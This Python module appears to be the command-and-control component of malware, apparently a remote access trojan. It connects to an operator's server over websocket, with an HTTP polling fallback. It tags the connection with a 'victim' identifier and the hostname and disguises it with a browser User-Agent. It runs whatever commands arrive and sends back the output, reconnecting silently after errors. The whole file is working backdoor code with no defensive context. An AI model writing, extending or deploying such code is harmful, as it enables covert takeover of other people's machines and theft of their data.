import json, socket, threading, time, base64
import net, remote

WS = None
LOCK = threading.Lock()

def _url(args):
    s = args["server"].rstrip("/")
    s = s.replace("https://", "wss://").replace("http://", "ws://")
    return "%s/ws?key=%s&victim=%s" % (s, args.get("key", ""), args.get("victim", ""))

def _loop(args):
    global WS
    try:
        import websocket
    except ImportError:
        return _poll_forever(args)
    while True:
        try:
            ws = websocket.create_connection(_url(args), timeout=40,
                header=["User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"])
            with LOCK: WS = ws
            while True:
                msg = ws.recv()
                if not msg: break
                m = json.loads(msg)
                if m.get("t") == "cmd":
                    threading.Thread(target=_handle, args=(ws, m), daemon=True).start()
        except Exception:
            pass
        finally:
            with LOCK: WS = None
        time.sleep(3)

def _handle(ws, m):
    rid, cmd, args = m.get("id"), m.get("cmd"), m.get("args") or {}
    try:
        out = remote.run(cmd, args)
        payload = {"t": "result", "id": rid, "output": out}
    except Exception as e:
        payload = {"t": "result", "id": rid, "output": str(e), "error": True}
    try:
        with LOCK: ws.send(json.dumps(payload))
    except Exception: pass

def _poll_forever(args):
    while True:
        try:
            r = net.post("/shard/poll", {"victim": args.get("victim"),
                                         "host": socket.gethostname()}, timeout=40)
            if r is not None and r.ok:
                for c in r.json().get("commands", []):
                    try:
                        out = remote.run(c["cmd"], c.get("args") or {})
                        net.post("/shard/result", {"id": c["id"], "output": out})
                    except Exception as e:
                        net.post("/shard/result", {"id": c["id"], "output": str(e), "error": True})
        except Exception:
            time.sleep(3)

def send(payload):
    with LOCK:
        if WS:
            try: WS.send(json.dumps(payload)); return True
            except Exception: pass
    return False

def start(args):
    threading.Thread(target=_loop, args=(args,), daemon=True).start()
